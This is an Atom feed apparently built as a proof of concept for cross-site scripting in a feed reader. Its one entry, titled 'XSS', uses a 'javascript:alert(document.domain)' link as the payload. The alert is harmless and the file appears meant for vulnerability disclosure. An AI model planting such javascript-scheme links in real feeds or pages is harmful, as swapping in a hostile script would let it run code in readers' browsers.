<feed xmlns="http://www.w3.org/2005/Atom" xml:lang="en">
<title type="text">PoC</title>
<link rel="alternate" type="text/html" href="https://csrf.jp"/>
<link rel="self" type="application/atom+xml" href="https://csrf.jp/brave/rss.php"/>
<updated>2021-05-04T14:00:00+09:00</updated>
<entry>
<title>XSS</title>
<link rel="alternate" type="text/html" href="javascript:alert(document.domain)"/>
<published>2021-05-04T23:30:00+09:00</published>
<updated>2021-05-05T23:30:00+09:00</updated>
<content type="html">
<![CDATA[ <img src="https://csrf.jp/test.png">dummy ]]>
</content>
</entry>
</feed>